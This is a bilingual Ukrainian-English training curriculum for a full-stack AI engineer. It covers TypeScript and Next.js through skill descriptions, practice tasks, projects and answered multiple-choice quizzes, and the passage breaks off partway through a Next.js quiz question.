# Full-stack AI Engineer

uk: Full-stack AI Engineer
en: Full-stack AI Engineer
order: 15

## Summary

uk: Доводить LLM-фічі до користувача повним стеком: TypeScript і Next.js на фронтенді, streaming-відповіді, tool calling і generative UI через AI SDK, звʼязка з Python-бекендом. Відповідає за те, щоб AI-фіча працювала в браузері швидко, передбачувано і з чесним інтерфейсом, а не лише як API.
en: Ships LLM features to users across the full stack: TypeScript and Next.js on the frontend, streaming answers, tool calling and generative UI with the AI SDK, and the link to a Python backend. Owns making an AI feature work in the browser fast, predictably and with an honest interface, not only as an API.

## Targets

| Skill | Middle | Senior |
| --- | --- | --- |
| python | 2 | 3 |
| testing | 2 | 3 |
| backend-api | 2 | 3 |
| api-design | 3 | 4 |
| docker-ci | 2 | 3 |
| llm-basics | 2 | 3 |
| llm-apis | 3 | 4 |
| structured-output | 2 | 3 |
| tool-calling | 2 | 3 |
| llm-cost-latency | 1 | 2 |
| rag-pipelines | 1 | 2 |
| eval-design | 2 | 3 |
| ai-ux | 2 | 3 |
| typescript | 3 | 4 |
| nextjs | 3 | 4 |
| ai-sdk-ui | 3 | 4 |
| fullstack-ai-integration | 2 | 4 |
| prompt-injection | 1 | 2 |
| llm-observability | 1 | 2 |
| ai-system-design | 2 | 3 |
| algorithms | 2 | 3 |
| interview-prep | 3 | 4 |

## Skill: typescript

uk: TypeScript для AI-застосунків
en: TypeScript for AI applications

### Description

uk: TypeScript на рівні продакшн-коду для розробника, що прийшов з Python: structural typing, union types і narrowing, discriminated unions, generics і utility types, `unknown` замість `any`, strict `tsconfig`. Runtime-частина: ES modules, `async`/`await` і Promises, event loop у Node.js, `fetch`, `AbortController` і Web Streams для streaming-відповідей. Оскільки типи зникають після компіляції, дані ззовні (відповіді API, JSON від моделі) перевіряються в runtime через Zod. Інструменти: pnpm, ESLint, Vitest. На TypeScript написані фронтенди й багато AI SDK (Vercel AI SDK, офіційні SDK Anthropic і OpenAI, MCP SDK).
en: Production-level TypeScript for a developer coming from Python: structural typing, union types and narrowing, discriminated unions, generics and utility types, `unknown` instead of `any`, a strict `tsconfig`. The runtime side: ES modules, `async`/`await` and Promises, the Node.js event loop, `fetch`, `AbortController` and Web Streams for streaming responses. Since types disappear after compilation, outside data (API responses, JSON from a model) is checked at runtime with Zod. Tooling: pnpm, ESLint, Vitest. Frontends and many AI SDKs (the Vercel AI SDK, the official Anthropic and OpenAI SDKs, the MCP SDK) are written in TypeScript.

### Sources

- [TypeScript Handbook](https://www.typescriptlang.org/docs/handbook/intro.html)
- [TypeScript: TSConfig Reference](https://www.typescriptlang.org/tsconfig/)
- [Zod documentation](https://zod.dev/)
- [Node.js: Learn](https://nodejs.org/en/learn)
- [MDN: Using promises](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide/Using_promises)
- [MDN: Streams API](https://developer.mozilla.org/en-US/docs/Web/API/Streams_API)
- [Vitest documentation](https://vitest.dev/guide/)

### Tasks

- uk: Створити проєкт через pnpm з `tsconfig`, де ввімкнено `strict` і `noUncheckedIndexedAccess`, ES modules і скрипти для `tsc --noEmit`, ESLint і Vitest.
  en: Create a project with pnpm with a `tsconfig` that enables `strict` and `noUncheckedIndexedAccess`, ES modules, and scripts for `tsc --noEmit`, ESLint and Vitest.
- uk: Описати події streaming-відповіді моделі як discriminated union (`text-delta`, `tool-call`, `error`, `finish`) і написати обробник зі `switch`, де гілка `default` перевіряє `never`, тож новий тип події без обробки дає помилку компіляції.
  en: Model the events of a streaming model response as a discriminated union (`text-delta`, `tool-call`, `error`, `finish`) and write a handler with a `switch` whose `default` branch checks `never`, so a new event type without handling fails to compile.
- uk: Описати відповідь API схемою Zod, вивести тип через `z.infer`, перевіряти відповідь `fetch` у runtime і покрити тестами невалідні payloads.
  en: Describe an API response with a Zod schema, derive the type with `z.infer`, validate the `fetch` response at runtime and cover invalid payloads with tests.
- uk: Викликати TypeScript SDK Anthropic або OpenAI зі streaming, друкувати текст по мірі надходження та скасовувати запит через `AbortController`.
  en: Call the Anthropic or OpenAI TypeScript SDK with streaming, print text as it arrives and cancel the request with an `AbortController`.
- uk: Прочитати SSE-потік з FastAPI-ендпоінта через `fetch`, `ReadableStream` і `TextDecoder`, коректно збираючи події, розрізані між chunks.
  en: Read an SSE stream from a FastAPI endpoint with `fetch`, `ReadableStream` and `TextDecoder`, correctly reassembling events split across chunks.
- uk: Виконати 20 запитів до моделі з обмеженням у 3 паралельні, retry з exponential backoff на 429 і `Promise.allSettled`, перевіривши поведінку тестами Vitest з замоканим `fetch`.
  en: Run 20 model requests with at most 3 in parallel, retry with exponential backoff on 429 and `Promise.allSettled`, and check the behaviour with Vitest tests over a mocked `fetch`.

### Project

uk: Типізований TypeScript-клієнт для власного LLM-бекенду (наприклад, API Enterprise Knowledge Assistant): (1) типи згенеровані з OpenAPI-схеми FastAPI, а відповіді додатково перевіряються Zod у runtime; (2) streaming-відповіді через SSE віддаються як async iterator зі скасуванням через `AbortSignal`; (3) timeouts і retry з backoff, помилки описані як discriminated union; (4) пакет зі strict `tsconfig`, ESLint і Vitest у CI, а CI падає, якщо згенеровані типи розійшлися зі схемою бекенду.
en: A typed TypeScript client for your own LLM backend (for example, the Enterprise Knowledge Assistant API): (1) types are generated from the FastAPI OpenAPI schema, and responses are also validated with Zod at runtime; (2) streaming answers over SSE are exposed as an async iterator with cancellation through an `AbortSignal`; (3) timeouts and retry with backoff, with errors modelled as a discriminated union; (4) a package with a strict `tsconfig`, ESLint and Vitest in CI, and CI fails when the generated types drift from the backend schema.

### Quiz: basic

#### 1

uk: Відповідь моделі описана типом `Answer`, і код робить `JSON.parse(text) as Answer`. Чому цього недостатньо?
en: A model response is described by an `Answer` type, and the code does `JSON.parse(text) as Answer`. Why is this not enough?

- [ ] uk: `as` повільніший за звичайне присвоєння й гальмує обробку відповіді
  en: `as` is slower than a plain assignment and slows down response handling
- [x] uk: Типи зникають після компіляції, тож `as` нічого не перевіряє в runtime
  en: Types disappear after compilation, so `as` checks nothing at runtime
- [ ] uk: `JSON.parse` не підтримує вкладені обʼєкти без явного reviver
  en: `JSON.parse` does not support nested objects without an explicit reviver
- [ ] uk: `as` працює лише з класами, а не з типами чи interfaces
  en: `as` only works with classes, not with types or interfaces

why.uk: Type assertion лише каже компілятору повірити на слово. Якщо модель поверне інше поле чи інший тип, помилка вилізе пізніше й далеко від джерела. Схема Zod перевіряє дані в момент отримання.
why.en: A type assertion only tells the compiler to take your word for it. If the model returns a different field or type, the error surfaces later and far from its source. A Zod schema checks the data the moment it arrives.

#### 2

uk: Чим `unknown` відрізняється від `any`?
en: How does `unknown` differ from `any`?

- [x] uk: Значення `unknown` не можна використати, доки тип не звужено перевіркою
  en: An `unknown` value cannot be used until its type is narrowed by a check
- [ ] uk: `unknown` дозволений лише в параметрах функцій, а `any` — будь-де
  en: `unknown` is allowed only in function parameters, while `any` is allowed anywhere
- [ ] uk: `unknown` перевіряється в runtime, а `any` лише під час компіляції
  en: `unknown` is checked at runtime, while `any` is checked only at compile time
- [ ] uk: Різниці немає, це синоніми для зворотної сумісності
  en: There is no difference; they are synonyms kept for backward compatibility

why.uk: `any` вимикає перевірку типів для значення й усього, що з нього випливає. `unknown` змушує спершу перевірити тип (`typeof`, `in`, схема), тому підходить для даних ззовні.
why.en: `any` turns off type checking for the value and everything derived from it. `unknown` forces you to check the type first (`typeof`, `in`, a schema), which makes it the right type for outside data.

#### 3

uk: Події стриму описані discriminated union, а в `default` гілці `switch` стоїть `const _exhaustive: never = event`. Що це дає?
en: Stream events are a discriminated union, and the `default` branch of a `switch` has `const _exhaustive: never = event`. What does this give you?

- [ ] uk: Невідомі події ігноруються в runtime без помилки
  en: Unknown events are ignored at runtime without an error
- [ ] uk: `switch` виконується швидше, бо компілятор його оптимізує
  en: The `switch` runs faster because the compiler optimises it
- [x] uk: Новий тип події без своєї гілки дає помилку компіляції
  en: A new event type without its own branch fails to compile
- [ ] uk: Можна не вказувати поле `type` у кожній події
  en: You can omit the `type` field on every event

why.uk: Коли всі варіанти оброблено, у `default` тип звужується до `never`. Якщо в union додати новий варіант, присвоєння `never` ламається, і компілятор показує місце, яке треба доповнити.
why.en: When every variant is handled, the type in `default` narrows to `never`. Adding a new variant to the union breaks the `never` assignment, and the compiler points at the place to update.

#### 4

uk: Треба отримати відповіді моделі на 10 незалежних питань. Код робить `for (const q of questions) results.push(await ask(q))`. Що не так?
en: You need model answers to 10 independent questions. The code does `for (const q of questions) results.push(await ask(q))`. What is wrong?

- [ ] uk: `await` у циклі заборонений і дає помилку компіляції
  en: `await` inside a loop is forbidden and fails to compile
- [ ] uk: Результати прийдуть у випадковому порядку
  en: The results will arrive in random order
- [ ] uk: Запити підуть паралельно й перевищать rate limit
  en: The requests will run in parallel and exceed the rate limit
- [x] uk: Запити йдуть послідовно, і час складається з усіх
  en: The requests run one after another, so their times add up

why.uk: Кожен `await` чекає завершення попереднього запиту. Для незалежних запитів краще запускати їх разом через `Promise.all` або `Promise.allSettled`, обмеживши паралельність під rate limit провайдера.
why.en: Each `await` waits for the previous request to finish. Independent requests are better started together with `Promise.all` or `Promise.allSettled`, with concurrency capped to the provider's rate limit.

#### 5

uk: Функція приймає `{ role: string; content: string }`. Їй передають обʼєкт класу `ChatMessage`, який не оголошує `implements`, але має ці поля. Що буде?
en: A function takes `{ role: string; content: string }`. It is given an instance of a `ChatMessage` class that does not declare `implements` but has these fields. What happens?

- [x] uk: Код компілюється, бо TypeScript порівнює форму обʼєкта, а не назву типу
  en: The code compiles, because TypeScript compares the object's shape, not the type name
- [ ] uk: Помилка компіляції, бо без `implements` клас не вважається сумісним із цим типом
  en: A compile error, because without `implements` the class is not treated as compatible with the type
- [ ] uk: Код компілюється, але в runtime виникне `TypeError`
  en: The code compiles, but a `TypeError` is thrown at runtime
- [ ] uk: Помилка компіляції, бо класи не можна передавати замість object types
  en: A compile error, because classes cannot be passed in place of object types

why.uk: TypeScript використовує structural typing, як `Protocol` у Python: сумісність визначається наявними полями й їхніми типами.
why.en: TypeScript uses structural typing, like `Protocol` in Python: compatibility is decided by the fields present and their types.

#### 6

uk: Навіщо під час читання streaming-відповіді викликати `decoder.decode(chunk, { stream: true })`?
en: Why call `decoder.decode(chunk, { stream: true })` when reading a streaming response?

- [ ] uk: Щоб браузер стиснув дані перед передачею
  en: So the browser compresses the data before sending it
- [ ] uk: Щоб декодер автоматично розбивав потік тексту на окремі SSE-події
  en: So the decoder automatically splits the text stream into separate SSE events
- [x] uk: Бо багатобайтовий символ UTF-8 може бути розрізаний між chunks
  en: Because a multi-byte UTF-8 character can be split across chunks
- [ ] uk: Бо без цього `fetch` не повертає `response.body`
  en: Because without it `fetch` does not return `response.body`

why.uk: Межі chunks не збігаються з межами символів. З `stream: true` декодер тримає незавершені байти до наступного chunk, інакше кирилиця чи emoji перетворюються на `�`. Межі SSE-подій теж треба збирати окремо в буфері.
why.en: Chunk boundaries do not match character boundaries. With `stream: true` the decoder keeps incomplete bytes until the next chunk; otherwise Cyrillic or emoji turn into `�`. SSE event boundaries also have to be reassembled separately in a buffer.

### Quiz: advanced

#### 1

uk: Код запускає 50 запитів до моделі через `Promise.all`, і один з них падає з помилкою. Що відбувається з рештою?
en: Code starts 50 model requests with `Promise.all`, and one of them fails. What happens to the rest?

- [ ] uk: Решта запитів автоматично скасовується через спільний abort signal, і токени більше не витрачаються
  en: The remaining requests are cancelled automatically through a shared abort signal, so no more tokens are spent
- [ ] uk: `Promise.all` чекає на всі запити й повертає масив з помилкою на місці невдалого
  en: `Promise.all` waits for every request and returns an array with the error in place of the failed one
- [x] uk: `Promise.all` одразу відхиляється, а решта запитів продовжує виконуватися й витрачати токени
  en: `Promise.all` rejects at once, while the other requests keep running and spending tokens
- [ ] uk: Невдалий запит автоматично повторюється, доки не завершиться успіхом
  en: The failed request is retried automatically until it succeeds

why.uk: Promise не скасовується сам по собі: `Promise.all` лише перестає чекати. Щоб зупинити решту, потрібен спільний `AbortController`; щоб зберегти успішні результати — `Promise.allSettled`, а обмеження паралельності захищає від rate limit.
why.en: A promise does not cancel itself: `Promise.all` only stops waiting. Stopping the rest needs a shared `AbortController`; keeping the successful results needs `Promise.allSettled`, and a concurrency cap protects against rate limits.

#### 2

uk: У Node.js-сервері route handler синхронно парсить 50-сторінковий PDF перед запитом до моделі. Під навантаженням усі запити, навіть прості, стають повільними. Чому і що робити?
en: In a Node.js server a route handler parses a 50-page PDF synchronously before calling the model. Under load every request, even simple ones, gets slow. Why, and what do you do?

- [x] uk: CPU-робота блокує event loop; винести парсинг у `worker_threads` або окремий сервіс
  en: CPU work blocks the event loop; move parsing to `worker_threads` or a separate service
- [ ] uk: Бракує памʼяті; збільшити `--max-old-space-size` і перезапустити сервер
  en: Memory is short; raise `--max-old-space-size` and restart the server
- [ ] uk: Модель відповідає повільно; ввімкнути streaming для всіх відповідей
  en: The model answers slowly; turn on streaming for every response
- [ ] uk: `await` у handler зайвий; прибрати його, щоб запити не чекали один на одного
  en: The `await` in the handler is unnecessary; remove it so requests stop waiting on each other

why.uk: Node.js виконує JavaScript в одному потоці. Поки синхронний парсинг займає CPU, event loop не обробляє інші запити. Асинхронні I/O-виклики до моделі не блокують, а важкі обчислення — блокують.
why.en: Node.js runs JavaScript on a single thread. While synchronous parsing holds the CPU, the event loop handles no other requests. Asynchronous I/O calls to the model do not block, but heavy computation does.

#### 3

uk: Бекенд на FastAPI, фронтенд на TypeScript. Типи запитів і відповідей вручну продубльовані з обох боків і регулярно розходяться. Який підхід найнадійніший?
en: The backend is FastAPI and the frontend is TypeScript. Request and response types are duplicated by hand on both sides and keep drifting apart. Which approach is most reliable?

- [ ] uk: Описати типи лише на фронтенді й видалити Pydantic-моделі з бекенду
  en: Define the types only on the frontend and remove the Pydantic models from the backend
- [ ] uk: Використовувати `any` для всіх відповідей API, щоб розбіжності не ламали збірку
  en: Use `any` for every API response so drift does not break the build
- [ ] uk: Перед кожним релізом вручну звіряти типи фронтенду й бекенду за спільним чеклистом команди
  en: Before every release, compare the frontend and backend types by hand against a shared team checklist
- [x] uk: Генерувати TypeScript-типи з OpenAPI-схеми бекенду і перевіряти в CI, що вони актуальні
  en: Generate the TypeScript types from the backend OpenAPI schema and check in CI that they are current

why.uk: Pydantic-моделі вже є єдиним джерелом правди, а FastAPI публікує з них OpenAPI-схему. Генерація типів (наприклад, `openapi-typescript`) і перевірка в CI перетворюють розбіжність на помилку збірки, а не на баг у production.
why.en: The Pydantic models are already the single source of truth, and FastAPI publishes an OpenAPI schema from them. Generating the types (for example, with `openapi-typescript`) and checking them in CI turns drift into a build error instead of a production bug.

#### 4

uk: Клієнт читає SSE-потік, ділить кожен chunk по `\n\n` і парсить кожну частину як JSON (після зрізання префікса `data: `). Зрідка трапляється `SyntaxError`. Яка причина?
en: A client reads an SSE stream, splits each chunk on `\n\n` and parses each part as JSON (after stripping the `data: ` prefix). Occasionally it throws a `SyntaxError`. What is the cause?

- [ ] uk: Сервер іноді надсилає подію без поля `data:`
  en: The server sometimes sends an event without a `data:` field
- [x] uk: Межі chunks не збігаються з межами подій, і неповна подія парситься раніше часу
  en: Chunk boundaries do not match event boundaries, so an incomplete event is parsed too early
- [ ] uk: `JSON.parse` не розбирає кирилицю й emoji без параметра `reviver`, тож такі події падають
  en: `JSON.parse` cannot parse Cyrillic or emoji without a `reviver` argument, so such events fail
- [ ] uk: Браузер обмежує розмір однієї SSE-події до 1 KB
  en: The browser limits a single SSE event to 1 KB

why.uk: Мережа ділить потік довільно, тож одна подія може прийти у двох chunks. Треба накопичувати текст у буфері, обробляти лише завершені події до `\n\n`, а хвіст лишати до наступного chunk.
why.en: The network splits the stream arbitrarily, so one event can arrive in two chunks. Accumulate the text in a buffer, handle only complete events up to `\n\n`, and keep the tail for the next chunk.

## Skill: nextjs

uk: Next.js App Router
en: Next.js App Router
requires: typescript

### Description

uk: Next.js як фреймворк для AI-застосунків: App Router з layouts і routing через папки, Server Components за замовчуванням і Client Components через `'use client'`, межа між ними та які props можуть її перетнути. Завантаження даних у Server Components, Server Actions для змін, Route Handlers для API та streaming-відповідей, streaming UI через `loading.tsx` і Suspense, обробка помилок через `error.tsx`, caching і revalidation. Основи React: компоненти й props, стан через `useState`/`useEffect`, рендер і повторний рендер, `key` у списках, controlled inputs. Секрети лише на сервері (пакет `server-only`, а префікс `NEXT_PUBLIC_` відкриває змінну браузеру), автентифікація з перевіркою доступу в кожній дії (proxy, `proxy.ts`, до Next.js 16 називався middleware, не є межею безпеки), timeouts для довгих LLM-викликів і деплой через Docker з `output: 'standalone'` або на Vercel.
en: Next.js as a framework for AI applications: the App Router with layouts and folder-based routing, Server Components by default and Client Components through `'use client'`, the boundary between them and which props may cross it. Data loading in Server Components, Server Actions for mutations, Route Handlers for APIs and streaming responses, streaming UI with `loading.tsx` and Suspense, error handling with `error.tsx`, caching and revalidation. React fundamentals: components and props, state with `useState`/`useEffect`, rendering and re-rendering, `key` in lists, controlled inputs. Secrets stay on the server (the `server-only` package, while the `NEXT_PUBLIC_` prefix exposes a variable to the browser), authentication with an access check in every action (the proxy, `proxy.ts`, called middleware before Next.js 16, is not a security boundary), timeouts for long LLM calls and deployment with Docker and `output: 'standalone'` or on Vercel.

### Sources

- [Next.js documentation](https://nextjs.org/docs)
- [Next.js: Server and Client Components](https://nextjs.org/docs/app/getting-started/server-and-client-components)
- [Next.js: Route Handlers](https://nextjs.org/docs/app/api-reference/file-conventions/route)
- [Next.js: Authentication](https://nextjs.org/docs/app/guides/authentication)
- [React: Server Components](https://react.dev/reference/rsc/server-components)
- [React: Server Functions](https://react.dev/reference/rsc/server-functions)

### Tasks

- uk: Написати клієнтський компонент `ChatInput` з controlled input і `useState`: список повідомлень рендерити через `map` зі стабільним `key` (id, а не індекс), показати в консолі, коли компонент рендериться повторно, і прибрати зайвий `useEffect`, що лише копіює один стан в інший.
  en: Write a `ChatInput` client component with a controlled input and `useState`: render the message list with `map` using a stable `key` (an id, not the index), log in the console when the component re-renders, and remove a needless `useEffect` that only copies one state into another.
- uk: Створити застосунок через `create-next-app` з TypeScript і App Router: спільний layout з навігацією, дві сторінки та динамічний route `app/chats/[id]/page.tsx`.
  en: Create an app with `create-next-app` using TypeScript and the App Router: a shared layout with navigation, two pages and a dynamic route `app/chats/[id]/page.tsx`.
- uk: Завантажити список розмов з PostgreSQL у Server Component, додати `loading.tsx` і `error.tsx` та переконатися, що драйвер бази не потрапив у клієнтський bundle.
  en: Load the list of conversations from PostgreSQL in a Server Component, add `loading.tsx` and `error.tsx`, and make sure the database driver did not end up in the client bundle.
- uk: Написати Server Action, що створює розмову: перевіряє сесію, валідує вхід через Zod і оновлює список через `revalidatePath`.
  en: Write a Server Action that creates a conversation: it checks the session, validates input with Zod and refreshes the list with `revalidatePath`.
- uk: Написати Route Handler `app/api/chat/route.ts`, що стрімить відповідь моделі через `ReadableStream`, і перевірити пошуком у `.next/static`, що API-ключа немає в браузерних файлах.
  en: Write a Route Handler `app/api/chat/route.ts` that streams a model response through a `ReadableStream`, and check by searching `.next/static` that the API key is not in the browser files.
- uk: Захистити сторінки, Server Actions і Route Handlers автентифікацією (Auth.js або інша бібліотека) так, щоб доступ перевірявся в самій дії чи handler, а не лише в proxy (`proxy.ts`, до Next.js 16 — middleware).
  en: Protect pages, Server Actions and Route Handlers with authentication (Auth.js or another library) so that access is checked inside the action or handler itself, not only in the proxy (`proxy.ts`, called middleware before Next.js 16).
- uk: Зібрати Docker-образ з `output: 'standalone'`, порівняти його розмір з наївним образом і передавати секрети через змінні середовища під час запуску.
  en: Build a Docker image with `output: 'standalone'`, compare its size with a naive image and pass secrets as environment variables at run time.

### Project

uk: Веб-застосунок для роботи з документами на Next.js: (1) сторінки списку, завантаження й перегляду, де Server Components читають з PostgreSQL, а повільні блоки стрімляться через Suspense; (2) зміни лише через Server Actions з валідацією Zod і revalidation; (3) автентифікація й доступ лише до власних документів, перевірені в кожній дії та Route Handler і покриті тестами; (4) секрети тільки на сервері, Docker-образ зі `standalone` і E2E-тест ключового сценарію через Playwright у CI.
en: A document management web app on Next.js: (1) list, upload and view pages where Server Components read from PostgreSQL and slow blocks stream through Suspense; (2) mutations only through Server Actions with Zod validation and revalidation; (3) authentication and access to one's own documents only, checked in every action and Route Handler and covered by tests; (4) secrets only on the server, a Docker image with `standalone`, and a Playwright E2E test of the key flow in CI.

### Quiz: basic

#### 1

uk: Де за замовчуванням виконується компонент у папці `app/` без директиви `'use client'`?
en: Where does a component in the `app/` folder without a `'use client'` directive run by default?

- [x] uk: На сервері, як Server Component
  en: On the server, as a Server Component
- [ ] uk: Лише в браузері, після hydration
  en: Only in the browser, after hydration
- [ ] uk: На edge, ближче до користувача
  en: On the edge, closer to the user
- [ ] uk: Під час збірки, лише один раз
  en: At build time, only once

why.uk: В App Router компоненти за замовчуванням серверні: вони можуть читати базу й секрети, а їхній код не потрапляє в браузер. `'use client'` позначає межу, з якої починаються клієнтські компоненти.
why.en: In the App Router components are server components by default: they can read the database and secrets, and their code is not shipped to the browser. `'use client'` marks the boundary where client components start.

#### 2

uk: Ключ моделі поклали в змінну `NEXT_PUBLIC_OPENAI_API_KEY`. Що відбудеться?
en: The model key was put into a `NEXT_PUBLIC_OPENAI_API_KEY` variable. What happens?

- [ ] uk: Next.js зашифрує ключ під час збірки й розшифрує його лише в браузері користувача
  en: Next.js encrypts the key at build time and decrypts it only in the user's browser
- [x] uk: Значення вбудується в JavaScript-bundle, і ключ побачить будь-хто
  en: The value is inlined into the JavaScript bundle, and anyone can see the key
- [ ] uk: Ключ буде доступний лише Server Components
  en: The key is available only to Server Components
- [ ] uk: Збірка впаде, бо ключі заборонено так називати
  en: The build fails because keys may not be named this way

why.uk: Префікс `NEXT_PUBLIC_` означає, що значення підставляється в клієнтський код під час збірки. Секрети мають бути без префікса й використовуватися лише в серверному коді.
why.en: The `NEXT_PUBLIC_` prefix means the value is substituted into client code at build time. Secrets must have no prefix and be used only in server code.

#### 3

uk: Компонент використовує `useState` і обробник `onClick`. Що потрібно?
en: A component uses `useState` and an `onClick` handler. What does it need?

- [ ] uk: Зробити його `async` і викликати `await` усередині
  en: Make it `async` and call `await` inside it
- [ ] uk: Перенести його в Route Handler
  en: Move it into a Route Handler
- [x] uk: Позначити файл директивою `'use client'`
  en: Mark the file with the `'use client'` directive
- [ ] uk: Додати `export const dynamic = 'force-static'`
  en: Add `export const dynamic = 'force-static'`

why.uk: Стан і обробники подій працюють лише в браузері, тож компонент має бути клієнтським. Решту сторінки краще лишити серверною й передати клієнтському компоненту дані через props.
why.en: State and event handlers work only in the browser, so the component must be a client component. The rest of the page is better kept on the server, passing data to the client component through props.

#### 4

uk: Де в Next.js розмістити endpoint, що стрімить відповідь моделі для чату в браузері?
en: Where in Next.js do you put an endpoint that streams a model response for a chat in the browser?

- [x] uk: У Route Handler, що повертає `Response` з потоком
  en: In a Route Handler that returns a `Response` with a stream
- [ ] uk: У `layout.tsx`, щоб потік жив між переходами сторінок
  en: In `layout.tsx`, so the stream stays alive across page navigations
- [ ] uk: У `next.config` через секцію `rewrites`
  en: In `next.config` through the `rewrites` section
- [ ] uk: У `loading.tsx`, бо він показується під час очікування
  en: In `loading.tsx`, because it shows while waiting

why.uk: Route Handler — це звичайний HTTP-endpoint з Web `Request` і `Response`, тож він може повернути `ReadableStream`. Саме так працюють streaming-чати, зокрема з AI SDK.
why.en: A Route Handler is a plain HTTP endpoint with a Web `Request` and `Response`, so it can return a `ReadableStream`. This is how streaming chats work, including with the AI SDK.

#### 5

uk: Що дає файл `loading.tsx` у сегменті route?
en: What does a `loading.tsx` file in a route segment give you?

- [ ] uk: Кешує дані сегмента на 60 секунд
  en: Caches the segment's data for 60 seconds
- [ ] uk: Заздалегідь завантажує сторінку, коли курсор наводять на посилання
  en: Preloads the next page in advance when the user hovers over a link
- [ ] uk: Показує прогрес збірки під час `next build`
  en: Shows build progress during `next build`
- [x] uk: Миттєво показує fallback, поки дані сегмента завантажуються
  en: Shows a fallback instantly while the segment's data loads

why.uk: `loading.tsx` обгортає сегмент у Suspense boundary. Користувач одразу бачить layout і fallback, а вміст підставляється, щойно повільний запит завершиться.
why.en: `loading.tsx` wraps the segment in a Suspense boundary. The user sees the layout and the fallback right away, and the content streams in as soon as the slow request finishes.

#### 6

uk: Server Action викликається лише з форми на захищеній сторінці. Чи потрібно в ній перевіряти сесію й валідувати вхід?
en: A Server Action is called only from a form on a protected page. Does it need to check the session and validate input?

- [ ] uk: Ні, бо до дії можна дістатися лише через цю сторінку
  en: No, because the action can only be reached through that page
- [x] uk: Так, бо Server Action — це публічний POST-endpoint
  en: Yes, because a Server Action is a public POST endpoint
- [ ] uk: Ні, бо Next.js сам перевіряє типи аргументів у runtime
  en: No, because Next.js checks argument types at runtime itself
- [ ] uk: Лише сесію, бо вхід уже перевірено в браузері
  en: Only the session, since input was already checked in the browser

why.uk: Next.js створює для кожної дії HTTP-endpoint, і його можна викликати напряму поза сторінкою. TypeScript-типи в runtime не перевіряються, тому авторизацію й валідацію (наприклад, Zod) роблять у самій дії.
why.en: Next.js creates an HTTP endpoint for every action, and it can be called directly outside the page. TypeScript types are not checked at runtime, so authorisation and validation (for example, with Zod) happen inside the action itself.

#### 7

uk: Список повідомлень рендериться через `messages.map(...)`, і елементи можуть додаватися на початок та видалятися. Що краще використати як `key`?
en: A message list is rendered with `messages.map(...)`, and items can be added at the start and removed. What is best to use as the `key`?

- [ ] uk: Індекс елемента в масиві
  en: The item's index in the array
- [ ] uk: `Math.random()`, щоб ключі точно не збігалися
  en: `Math.random()`, so the keys never collide
- [x] uk: Стабільний унікальний id повідомлення
  en: A stable unique message id
- [ ] uk: `key` не потрібен, бо React порівнює елементи за вмістом
  en: No `key` is needed, because React compares items by content

why.uk: React за `key` розуміє, який елемент є тим самим між рендерами, і зберігає його стан. З індексом після вставки на початок стан (наприклад, введений текст) переїде до іншого елемента, а випадковий ключ щоразу перестворює всі елементи.
why.en: React uses `key` to tell which element is the same between renders and preserves its state. With an index, after an insertion at the start the state (for example, typed text) moves to a different element, and a random key recreates every element on each render.

### Quiz: advanced

#### 1

uk: Server Component передає в Client Component як prop екземпляр класу `LLMClient` з методами. Що станеться і як правильно?
en: A Server Component passes an `LLMClient` class instance with methods to a Client Component as a prop. What happens, and what is right?

- [ ] uk: Все працює, а методи виконуються на сервері через RPC
  en: It works, and the methods run on the server over RPC
- [ ] uk: Все працює, але клієнт отримає копію з методами в bundle
  en: It works, but the client gets a copy with its methods in the bundle
- [x] uk: Помилка: props мають бути серіалізовними; передати дані або Server Action
  en: An error: props must be serialisable; pass data or a Server Action
- [ ] uk: Помилка лише в dev-режимі, а в production prop стане `undefined` мовчки
  en: An error only in dev mode, while in production the prop silently becomes `undefined`

why.uk: Межа між серверними й клієнтськими компонентами — це мережева межа: props серіалізуються. Класи з методами й функції її не перетинають, окрім Server Actions, які передаються як посилання на серверний endpoint.
why.en: The boundary between server and client components is a network boundary: props are serialised. Classes with methods and functions do not cross it, except Server Actions, which are passed as references to a server endpoint.

#### 2

uk: Доступ до `/admin` перевіряється лише в proxy (`proxy.ts`, до Next.js 16 — middleware) за matcher. Чому цього мало?
en: Access to `/admin` is checked only in the proxy (`proxy.ts`, called middleware before Next.js 16) through a matcher. Why is this not enough?

- [ ] uk: Proxy виконується лише при першому завантаженні сторінки
  en: The proxy runs only on the first page load
- [ ] uk: Proxy не має доступу до cookies, тож не бачить сесії
  en: The proxy cannot read cookies, so it cannot see the session
- [ ] uk: Proxy виконується вже після рендеру сторінки на сервері, тож захищені дані вже віддано клієнту
  en: The proxy runs only after the page renders on the server, so the protected data is already sent to the client
- [x] uk: Server Actions і Route Handlers можна викликати напряму, а matcher легко щось пропускає
  en: Server Actions and Route Handlers can be called directly, and a matcher easily misses something

why.uk: Proxy (раніше middleware) зручний для швидких редиректів, але не є межею безпеки: шлях може не потрапити в matcher, а були й вразливості з його обходом. Перевірку доступу дублюють у шарі доступу до даних, у кожній дії та handler.
why.en: The proxy (formerly middleware) is handy for quick redirects but is not a security boundary: a path may not match, and there have been vulnerabilities that bypass it. The access check is repeated in the data access layer, in every action and handler.

#### 3

uk: Route Handler зі streaming-відповіддю моделі на serverless-хостингу іноді обривається приблизно на 60-й секунді, хоча модель ще генерує. Що з цього випливає?
en: A Route Handler streaming a model response on serverless hosting sometimes gets cut off at about 60 seconds while the model is still generating. What follows from this?

- [ ] uk: Streaming-відповідь не рахується в ліміт часу функції, тож причина в нестабільній мережі користувача
  en: A streaming response does not count toward the function's time limit, so the cause is the user's unstable network
- [ ] uk: Ліміт задає `max_tokens` провайдера, тож його треба збільшити
  en: The limit comes from the provider's `max_tokens`, so it must be raised
- [x] uk: Функція має ліміт часу виконання; його піднімають через `maxDuration` у межах плану хостингу
  en: The function has an execution time limit; raise it with `maxDuration` within the hosting plan's maximum
- [ ] uk: Ліміт діє лише на Server Components, а Route Handlers його не мають
  en: The limit applies only to Server Components, while Route Handlers have none

why.uk: Serverless-функція живе обмежений час навіть тоді, коли вона стрімить: після ліміту зʼєднання закривається. У Route Handler експортують `export const maxDuration = …`, але верхня межа залежить від плану й платформи. Якщо задача довша за неї, потрібна фонова задача (див. інтеграцію з Python-бекендом).
why.en: A serverless function lives for a limited time even while it streams: after the limit the connection is closed. In a Route Handler you export `export const maxDuration = …`, but the upper bound depends on the plan and platform. If the job takes longer than that, you need a background job (see the Python backend integration).

#### 4

uk: Server Component послідовно робить три `await`: профіль, розмови й ліміти. Запити незалежні, сторінка відкривається 1,5 с. Що зробити?
en: A Server Component makes three sequential `await`s: the profile, conversations and limits. The queries are independent, and the page takes 1.5 s to open. What do you do?

- [ ] uk: Перенести всі три запити в `useEffect` у Client Component
